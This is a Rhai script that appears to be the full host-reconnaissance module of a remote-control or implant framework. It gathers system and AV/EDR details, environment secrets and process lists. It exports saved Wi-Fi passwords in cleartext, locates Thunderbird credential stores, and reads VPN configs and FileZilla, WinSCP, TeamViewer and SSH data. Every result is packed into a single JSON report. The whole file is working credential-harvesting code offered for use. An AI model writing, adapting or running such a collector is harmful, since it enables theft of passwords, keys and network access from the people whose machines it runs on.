// recon_full.rhai - full host-recon driver.
//
// Merges every A5 recon collector plus the classic sysinfo/env_audit data
// into ONE JSON report:
//
// {
// "schema": "rcm.recon_full.v1",
// "sysinfo": <internal_sysinfo_json()>,
// "sysinfo_ex": <internal_sysinfo_ex()> (av_edr, domain, uptime,
// drives, boot time, full env),
// "processes": <internal_ps_ex()> (rich process list),
// "wifi": {...}, "mail": {...}, "vpn": {...},
// "remote_access": {...}, "software": {...}, "recent_files": {...}
// }
//
// The env_audit highlight list rides inside sysinfo_ex.env (full dump) and
// sysinfo_ex.env_secrets (highlighted subset).
//
// Extensions are standalone (no include mechanism), so the per-section
// collectors below are the compact inlines of recon_wifi/mail/vpn/
// remoteaccess/software/recentfiles - keep the JSON shapes in sync.
//
// NOTE (rhai/sync): script `fn`s cannot mutate outer scope; helpers are pure
// and accumulation is inline.

fn json_escape(s) {
    let out = "";
    for c in s {
        if c == '\\' { out += "\\\\"; }
        else if c == '"' { out += "\\\""; }
        else if c == '\n' { out += "\\n"; }
        else if c == '\r' { out += "\\r"; }
        else if c == '\t' { out += "\\t"; }
        else { out += c; }
    }
    out
}

fn xml_tag(xml, tag) {
    let parts = xml.split("<" + tag + ">");
    if parts.len() < 2 { return ""; }
    let endp = parts[1].split("</" + tag + ">");
    if endp.len() < 1 { return ""; }
    let o = endp[0];
    o.trim();
    return o;
}

fn after_colon(line) {
    let parts = line.split(":");
    if parts.len() < 2 { return ""; }
    let out = parts[1];
    let i = 2;
    while i < parts.len() { out += ":" + parts[i]; i += 1; }
    out.trim();
    return out;
}

fn profile_json(ssid, auth, key, source) {
    "{\"ssid\":\"" + json_escape(ssid) + "\""
        + ",\"auth\":\"" + json_escape(auth) + "\""
        + ",\"key\":\"" + json_escape(key) + "\""
        + ",\"source\":\"" + json_escape(source) + "\"}"
}

fn artifact_json(client, kind, path, size) {
    "{\"client\":\"" + json_escape(client) + "\""
        + ",\"kind\":\"" + json_escape(kind) + "\""
        + ",\"path\":\"" + json_escape(path) + "\""
        + ",\"size\":" + size + "}"
}

fn entry_json(tool, kind, name, detail) {
    "{\"tool\":\"" + json_escape(tool) + "\""
        + ",\"kind\":\"" + json_escape(kind) + "\""
        + ",\"name\":\"" + json_escape(name) + "\""
        + ",\"detail\":\"" + json_escape(detail) + "\"}"
}

fn app_json(name, version, publisher, source) {
    "{\"name\":\"" + json_escape(name) + "\""
        + ",\"version\":\"" + json_escape(version) + "\""
        + ",\"publisher\":\"" + json_escape(publisher) + "\""
        + ",\"source\":\"" + json_escape(source) + "\"}"
}

fn reg_str(hive, key, value) {
    let v = internal_reg_read(hive, key, value);
    if v.starts_with("Error") { return ""; }
    v
}

let is_win = internal_env("OS") == "Windows_NT";
let sep = if is_win { "\\" } else { "/" };

// ── Native sections (JSON verbatim) ─────────────────────────────────────────

let sysinfo_basic = internal_sysinfo_json();
let sysinfo_ex = internal_sysinfo_ex();
let ps_ex = internal_ps_ex();
if !sysinfo_ex.starts_with("{") { sysinfo_ex = "{\"error\":\"sysinfo_ex unavailable\"}"; }
if !ps_ex.starts_with("[") { ps_ex = "[]"; }

// ── Wi-Fi (compact inline of recon_wifi.rhai) ───────────────────────────────

let wifi_profiles = "";
let wifi_count = 0;
let wifi_seen = "\n";
if is_win {
    let scratch = internal_env("TEMP") + sep + "wlanx_" + internal_crc32(internal_hostname());
    internal_mkdir(scratch);
    exec_os("netsh wlan export profiles key=clear folder=\"" + scratch + "\"");
    let listing = internal_ls(scratch);
    if internal_json_get(listing, "error") == "null" {
        let i = 0;
        loop {
            let name = internal_json_get(listing, i.to_string() + ".name");
            if name == "null" { break; }
            i += 1;
            if !name.to_lower().ends_with(".xml") { continue; }
            let xml = internal_read(scratch + sep + name);
            if xml.len() == 0 || xml.starts_with("Error") { continue; }
            let ssid = xml_tag(xml, "name");
            if ssid.len() > 0 && !wifi_seen.contains("\n" + ssid + "\n") {
                wifi_seen += ssid + "\n";
                if wifi_profiles.len() > 0 { wifi_profiles += ","; }
                wifi_profiles += profile_json(ssid, xml_tag(xml, "authentication"),
                    xml_tag(xml, "keyMaterial"), "netsh-export");
                wifi_count += 1;
            }
        }
    }
    internal_delete(scratch);
    let list_out = exec_os("netsh wlan show profiles");
    for line in list_out.split("\n") {
        if line.contains("All User Profile") {
            let ssid = after_colon(line);
            if ssid.len() == 0 || wifi_seen.contains("\n" + ssid + "\n") { continue; }
            wifi_seen += ssid + "\n";
            let detail = exec_os("netsh wlan show profile name=\"" + ssid + "\" key=clear");
            let auth = "";
            let key = "";
            for dl in detail.split("\n") {
                if dl.contains("Authentication") { auth = after_colon(dl); }
                if dl.contains("Key Content") { key = after_colon(dl); }
            }
            if wifi_profiles.len() > 0 { wifi_profiles += ","; }
            wifi_profiles += profile_json(ssid, auth, key, "netsh-show");
            wifi_count += 1;
        }
    }
} else {
    let nm_dir = "/etc/NetworkManager/system-connections";
    let listing = internal_ls(nm_dir);
    if internal_json_get(listing, "error") == "null" {
        let i = 0;
        loop {
            let name = internal_json_get(listing, i.to_string() + ".name");
            if name == "null" { break; }
            i += 1;
            let body = internal_read(nm_dir + "/" + name);
            if body.len() == 0 || body.starts_with("Error") { continue; }
            let ssid = "";
            let key = "";
            for line in body.split("\n") {
                let t = line;
                t.trim();
                if t.starts_with("ssid=") { ssid = t.sub_string(5, t.len() - 5); }
                if t.starts_with("psk=")  { key  = t.sub_string(4, t.len() - 4); }
            }
            if ssid.len() > 0 && !wifi_seen.contains("\n" + ssid + "\n") {
                wifi_seen += ssid + "\n";
                if wifi_profiles.len() > 0 { wifi_profiles += ","; }
                wifi_profiles += profile_json(ssid, "wpa-psk", key, "networkmanager");
                wifi_count += 1;
            }
        }
    }
}
let wifi_json = "{\"count\":" + wifi_count + ",\"profiles\":[" + wifi_profiles + "]}";

// ── Mail (compact inline of recon_mail.rhai) ────────────────────────────────

let mail_artifacts = "";
let mail_count = 0;
let oprofiles = "";
let ocount = 0;
if is_win {
    let pk = "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows Messaging Subsystem\\Profiles";
    let subs = internal_reg_enum_keys("HKCU", pk);
    if !subs.starts_with("Error") {
        let i = 0;
        loop {
            let name = internal_json_get(subs, i.to_string());
            if name == "null" { break; }
            i += 1;
            if oprofiles.len() > 0 { oprofiles += ","; }
            oprofiles += "{\"name\":\"" + json_escape(name) + "\"}";
            ocount += 1;
        }
    }
}
let tb_root = if is_win {
    internal_env("APPDATA") + "\\Thunderbird"
} else {
    internal_env("HOME") + "/.thunderbird"
};
let prof_ini = tb_root + sep + "profiles.ini";
if internal_exists(prof_ini) == "true" {
    let ini = internal_read(prof_ini);
    if !ini.starts_with("Error") {
        for line in ini.split("\n") {
            let t = line;
            t.trim();
            if t.starts_with("Path=") {
                let rel = t.sub_string(5, t.len() - 5);
                rel.trim();
                let pdir = tb_root + sep + rel;
                let nss = ["logins.json", "key4.db", "cert9.db"];
                for f in nss {
                    let p = pdir + sep + f;
                    if internal_exists(p) == "true" {
                        let size = parse_int(internal_file_size(p));
                        if size >= 0 {
                            if mail_artifacts.len() > 0 { mail_artifacts += ","; }
                            mail_artifacts += artifact_json("thunderbird", "nss-store", p, size);
                            mail_count += 1;
                        }
                    }
                }
            }
        }
    }
}
let mail_json = "{\"outlook_profile_count\":" + ocount
    + ",\"outlook_profiles\":[" + oprofiles + "]"
    + ",\"artifact_count\":" + mail_count
    + ",\"artifacts\":[" + mail_artifacts + "]}";

// ── VPN (compact inline of recon_vpn.rhai) ──────────────────────────────────

let vpn_artifacts = "";
let vpn_count = 0;
let inline_cap = 32 * 1024;
let vpn_dirs = [];
if is_win {
    let up = internal_env("USERPROFILE");
    vpn_dirs = [
        ["openvpn",   up + "\\OpenVPN\\config"],
        ["wireguard", internal_env("ProgramFiles") + "\\WireGuard\\Data\\Configurations"],
        ["nordvpn",   internal_env("LOCALAPPDATA") + "\\NordVPN"],
        ["protonvpn", internal_env("LOCALAPPDATA") + "\\ProtonVPN"]
    ];
} else {
    vpn_dirs = [
        ["openvpn",   "/etc/openvpn"],
        ["wireguard", "/etc/wireguard"],
        ["nm-vpn",    "/etc/NetworkManager/system-connections"]
    ];
}
for d in vpn_dirs {
    let listing = internal_ls(d[1]);
    if internal_json_get(listing, "error") != "null" { continue; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i.to_string() + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i.to_string() + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i.to_string() + ".size"));
        i += 1;
        if is_dir { continue; }
        let ln = name.to_lower();
        if !ln.ends_with(".ovpn") && !ln.ends_with(".conf") && !ln.ends_with(".nmconnection")
            && !ln.ends_with(".json") && !ln.ends_with(".txt") { continue; }
        let full = d[1] + sep + name;
        let content = "";
        if size > 0 && size <= inline_cap {
            let body = internal_read(full);
            if !body.starts_with("Error") { content = body; }
        }
        if vpn_artifacts.len() > 0 { vpn_artifacts += ","; }
        vpn_artifacts += "{\"client\":\"" + json_escape(d[0]) + "\""
            + ",\"path\":\"" + json_escape(full) + "\""
            + ",\"size\":" + size
            + ",\"content\":\"" + json_escape(content) + "\"}";
        vpn_count += 1;
    }
}
let vpn_json = "{\"count\":" + vpn_count + ",\"artifacts\":[" + vpn_artifacts + "]}";

// ── Remote access (compact inline of recon_remoteaccess.rhai) ───────────────

let ra_entries = "";
let ra_count = 0;
if is_win {
    let winscp_key = "Software\\Martin Prikryl\\WinSCP 2\\Sessions";
    let subs = internal_reg_enum_keys("HKCU", winscp_key);
    if !subs.starts_with("Error") {
        let i = 0;
        loop {
            let sname = internal_json_get(subs, i.to_string());
            if sname == "null" { break; }
            i += 1;
            let host = reg_str("HKCU", winscp_key + "\\" + sname, "HostName");
            if ra_entries.len() > 0 { ra_entries += ","; }
            ra_entries += entry_json("winscp", "session", sname, "host=" + host);
            ra_count += 1;
        }
    }
    let fz = internal_env("APPDATA") + "\\FileZilla\\sitemanager.xml";
    if internal_exists(fz) == "true" {
        let body = internal_read(fz);
        if body.starts_with("Error") { body = ""; }
        if ra_entries.len() > 0 { ra_entries += ","; }
        ra_entries += entry_json("filezilla", "xml-store", fz, body);
        ra_count += 1;
    }
    let tv_id = internal_reg_read("HKLM", "SOFTWARE\\TeamViewer", "ClientID");
    if !tv_id.starts_with("Error") {
        if ra_entries.len() > 0 { ra_entries += ","; }
        ra_entries += entry_json("teamviewer", "client-id", "TeamViewer", tv_id);
        ra_count += 1;
    }
} else {
    let home = internal_env("HOME");
    let ssh_cfg = home + "/.ssh/config";
    if internal_exists(ssh_cfg) == "true" {
        let body = internal_read(ssh_cfg);
        if !body.starts_with("Error") {
            if ra_entries.len() > 0 { ra_entries += ","; }
            ra_entries += entry_json("ssh", "config", ssh_cfg, body);
            ra_count += 1;
        }
    }
}
let ra_json = "{\"count\":" + ra_count + ",\"entries\":[" + ra_entries + "]}";

// ── Installed software (compact inline of recon_software.rhai) ──────────────

let sw_apps = "";
let sw_count = 0;
let sw_seen = "\n";
if is_win {
    let hives = [
        ["HKLM", "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall", "hklm-64"],
        ["HKLM", "SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall", "hklm-32"],
        ["HKCU", "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall", "hkcu"]
    ];
    for h in hives {
        let subs = internal_reg_enum_keys(h[0], h[1]);
        if subs.starts_with("Error") { continue; }
        let i = 0;
        loop {
            let sub = internal_json_get(subs, i.to_string());
            if sub == "null" { break; }
            i += 1;
            let key = h[1] + "\\" + sub;
            let name = reg_str(h[0], key, "DisplayName");
            if name.len() == 0 { continue; }
            let lname = name.to_lower();
            if sw_seen.contains("\n" + lname + "\n") { continue; }
            sw_seen += lname + "\n";
            if sw_apps.len() > 0 { sw_apps += ","; }
            sw_apps += app_json(name, reg_str(h[0], key, "DisplayVersion"),
                reg_str(h[0], key, "Publisher"), h[2]);
            sw_count += 1;
        }
    }
} else {
    let listing = internal_ls("/usr/share/applications");
    if internal_json_get(listing, "error") == "null" {
        let i = 0;
        loop {
            let name = internal_json_get(listing, i.to_string() + ".name");
            if name == "null" { break; }
            i += 1;
            if !name.ends_with(".desktop") { continue; }
            let app = name.sub_string(0, name.len() - 8);
            let lname = app.to_lower();
            if sw_seen.contains("\n" + lname + "\n") { continue; }
            sw_seen += lname + "\n";
            if sw_apps.len() > 0 { sw_apps += ","; }
            sw_apps += app_json(app, "", "", "desktop");
            sw_count += 1;
        }
    }
}
let sw_json = "{\"count\":" + sw_count + ",\"apps\":[" + sw_apps + "]}";

// ── Recent files (compact inline of recon_recentfiles.rhai) ─────────────────

let rf_items = "";
let rf_count = 0;
if is_win {
    let recent_dir = internal_env("APPDATA") + "\\Microsoft\\Windows\\Recent";
    let listing = internal_ls(recent_dir);
    if internal_json_get(listing, "error") == "null" {
        let i = 0;
        loop {
            let name = internal_json_get(listing, i.to_string() + ".name");
            if name == "null" { break; }
            let is_dir = internal_json_get(listing, i.to_string() + ".is_dir") == "true";
            let modified = internal_json_get(listing, i.to_string() + ".mod_time");
            i += 1;
            if is_dir || rf_count >= 200 { continue; }
            if rf_items.len() > 0 { rf_items += ","; }
            rf_items += "{\"name\":\"" + json_escape(name) + "\""
                + ",\"path\":\"" + json_escape(recent_dir + sep + name) + "\""
                + ",\"modified\":" + (if modified == "null" { "0" } else { modified })
                + ",\"source\":\"recent\"}";
            rf_count += 1;
        }
    }
} else {
    let xbel = internal_env("HOME") + "/.local/share/recently-used.xbel";
    if internal_exists(xbel) == "true" {
        let body = internal_read(xbel);
        if !body.starts_with("Error") {
            let rest = body;
            loop {
                if rf_count >= 200 { break; }
                let parts = rest.split("href=\"");
                if parts.len() < 2 { break; }
                let tail = parts[1];
                let endp = tail.split("\"");
                if endp.len() < 1 { break; }
                let href = endp[0];
                let path = if href.starts_with("file://") {
                    href.sub_string(7, href.len() - 7)
                } else { href };
                let nm_parts = path.split("/");
                let nm = nm_parts[nm_parts.len() - 1];
                if rf_items.len() > 0 { rf_items += ","; }
                rf_items += "{\"name\":\"" + json_escape(nm) + "\""
                    + ",\"path\":\"" + json_escape(path) + "\""
                    + ",\"modified\":0,\"source\":\"xbel\"}";
                rf_count += 1;
                rest = tail;
            }
        }
    }
}
let rf_json = "{\"count\":" + rf_count + ",\"items\":[" + rf_items + "]}";

// ── Merged report ───────────────────────────────────────────────────────────

return "{\"schema\":\"rcm.recon_full.v1\""
    + ",\"sysinfo\":" + sysinfo_basic
    + ",\"sysinfo_ex\":" + sysinfo_ex
    + ",\"processes\":" + ps_ex
    + ",\"wifi\":" + wifi_json
    + ",\"mail\":" + mail_json
    + ",\"vpn\":" + vpn_json
    + ",\"remote_access\":" + ra_json
    + ",\"software\":" + sw_json
    + ",\"recent_files\":" + rf_json
    + "}";
